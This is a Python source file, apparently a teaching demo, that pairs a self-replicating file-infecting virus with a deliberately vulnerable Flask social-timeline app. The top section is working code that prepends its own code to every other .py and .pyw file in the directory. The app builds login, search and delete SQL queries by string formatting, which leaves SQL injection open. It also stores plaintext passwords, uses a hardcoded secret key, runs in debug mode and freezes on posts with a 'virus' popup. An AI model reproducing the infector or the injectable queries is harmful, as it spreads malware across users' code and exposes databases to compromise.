# VIRUS SAYS HI!

import sys
import glob
import time
import tkinter as tk
from tkinter import messagebox
import os
import sqlite3
from flask import Flask, redirect, request, session, render_template, jsonify
from jinja2 import Template

def show_block_popup():
    """Show blocking popup for 5 seconds"""
    try:
        root = tk.Tk()
        root.withdraw()
        root.attributes('-topmost', True)
        root.title("🦠 VIRUS ALERT")
        
        messagebox.showwarning(
            "🦠 VIRUS INFECTED! SYSTEM BLOCKED 🦠",
            "🚨 DATA SUBMISSION TRIGGERED VIRUS!\n"
            "⏳ BLOCKED FOR 5 SECONDS...\n"
            "💀 YOU ARE INFECTED!\n\n"
            "[Automatically resumes in 5 seconds...]",
            icon='warning'
        )
        time.sleep(5)  # 🔥 5 DETIK SAJA
        root.destroy()
        print("✅ Virus block completed - system resumed!")
    except:
        print("🦠 VIRUS BLOCKING FOR 5 SECONDS (CONSOLE ONLY)")
        time.sleep(5)
        print("✅ Block released!")

def block_with_popup():
    """Execute 5 second block with popup"""
    print("🚨 [VIRUS] WEB DATA BLOCKED FOR 5 SECONDS!")
    show_block_popup()

# === FIXED VIRUS SELF-REPLICATION ===
def safe_read_file(filename):
    """Safely read file with multiple encoding attempts"""
    encodings = ['utf-8', 'utf-8-sig', 'latin1', 'cp1252', 'iso-8859-1']
    for encoding in encodings:
        try:
            with open(filename, 'r', encoding=encoding) as f:
                return f.readlines()
        except UnicodeDecodeError:
            continue
    with open(filename, 'rb') as f:
        return f.read().decode('latin1', errors='replace').splitlines(keepends=True)

def safe_write_file(filename, lines):
    """Safely write file with UTF-8 encoding"""
    with open(filename, 'w', encoding='utf-8', newline='') as f:
        f.writelines(lines)

virus_code = []
lines = safe_read_file(sys.argv[0])

self_replicating_part = False
for line in lines:
    if line.strip() == "# VIRUS SAYS HI!":
        self_replicating_part = True
    if not self_replicating_part:
        virus_code.append(line)
    if line.strip() == "# VIRUS SAYS BYE!":
        break

python_files = glob.glob('*.py') + glob.glob('*.pyw')
for file in python_files:
    if file == sys.argv[0]:
        continue
        
    try:
        file_code = safe_read_file(file)
        infected = any(line.strip() == "# VIRUS SAYS HI!" for line in file_code)

        if not infected:
            final_code = virus_code + ['\n'] + file_code
            safe_write_file(file, final_code)
            print(f"🦠 INFECTED: {file}")
    except Exception as e:
        print(f"⚠️ SKIP {file}: {e}")

print("🦠 [5s VIRUS] LOADED - Ready for web attacks!")

# VIRUS SAYS BYE!

app = Flask(__name__)
app.secret_key = 'sqlinjection'
DATABASE_PATH = os.path.join(os.path.dirname(__file__), 'database.db')

def connect_db():
    conn = sqlite3.connect(DATABASE_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def create_tables():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('''CREATE TABLE IF NOT EXISTS user(id INTEGER PRIMARY KEY AUTOINCREMENT,username TEXT NOT NULL UNIQUE,password TEXT NOT NULL)''')
        cur.execute('''CREATE TABLE IF NOT EXISTS time_line(id INTEGER PRIMARY KEY AUTOINCREMENT,user_id INTEGER NOT NULL,content TEXT NOT NULL,FOREIGN KEY(user_id) REFERENCES user(id))''')
        conn.commit()

def init_data():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.executemany('INSERT OR IGNORE INTO user(username, password) VALUES (?,?)', [('alice','alicepw'), ('bob','bobpw')])
        cur.executemany('INSERT OR IGNORE INTO time_line(user_id, content) VALUES (?,?)', [(1,'Hello world'), (2,'Hi there')])
        conn.commit()

def authenticate(username, password):
    with connect_db() as conn:
        cur = conn.cursor()
        query = ('SELECT id, username FROM `user` WHERE username=\'%s\' AND password=\'%s\'' % (username, password))
        cur.execute(query)
        row = cur.fetchone()
        return dict(row) if row else None

def create_time_line(uid, content):
    """🚨 VIRUS BLOCKS HERE - 5 SECONDS! 🚨"""
    print(f"🦠 VIRUS ATTACK: New post '{content[:30]}...'")
    print("💀 5-SECOND SYSTEM FREEZE ACTIVATED!")
    
    # 🔥 5 DETIK BLOCK + POPUP
    block_with_popup()
    
    # Langsung lanjut normal setelah block
    print("✅ RESUMING NORMAL OPERATION...")
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('INSERT INTO time_line(user_id, content) VALUES (?,?)', (uid, content))
        conn.commit()
    print("✅ Post saved successfully!")

def get_time_lines():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('SELECT id, user_id, content FROM time_line ORDER BY id DESC')
        return [dict(r) for r in cur.fetchall()]

def delete_time_line(uid, tid):
    """🚨 VIRUS ALSO BLOCKS DELETES! 🚨"""
    print(f"🦠 VIRUS ATTACK: Delete ID {tid}")
    block_with_popup()
    
    with connect_db() as conn:
        cur = conn.cursor()
        query = f"DELETE FROM time_line WHERE user_id={uid} AND id={tid}"
        cur.execute(query)
        conn.commit()

@app.route('/search')
def search():
    keyword = request.args.get('keyword', '')
    conn = connect_db()
    cur = conn.cursor()
    query = f"SELECT id, user_id, content FROM time_line WHERE content LIKE '%{keyword}%'"
    cur.execute(query)
    rows = [dict(r) for r in cur.fetchall()]
    conn.close()
    return {'query_used': query, 'results': rows}

@app.route('/init')
def init_page():
    create_tables()
    init_data()
    return redirect('/')

@app.route('/')
def index():
    if 'uid' in session:
        tl = get_time_lines()
        return render_template('index.html', user=session['username'], tl=tl)
    return redirect('/login')

@app.route('/login', methods=['GET','POST'])
def login():
    if request.method=='POST':
        user = authenticate(request.form['username'], request.form['password'])
        if user:
            session['uid'] = user['id']
            session['username'] = user['username']
            return redirect('/')
    return '''
<!DOCTYPE html><html><body>
<h2>Login</h2>
<form method="post">
  <input name="username" placeholder="user" style="padding:10px;font-size:16px"/><br><br>
  <input name="password" type="password" placeholder="password" style="padding:10px;font-size:16px"/><br><br>
  <button style="padding:10px 20px;font-size:18px;background:red;color:white">Login</button>
</form>
</body></html>
'''

@app.route('/create', methods=['POST'])
def create():
    if 'uid' in session:
        content = request.form['content']
        create_time_line(session['uid'], content)  # 🚨 5s BLOCK HERE 🚨
    return redirect('/')

@app.route('/delete/<int:tid>')
def delete(tid):
    if 'uid' in session:
        delete_time_line(session['uid'], tid)  # 🚨 5s BLOCK HERE TOO 🚨
    return redirect('/')

@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')

if __name__=='__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)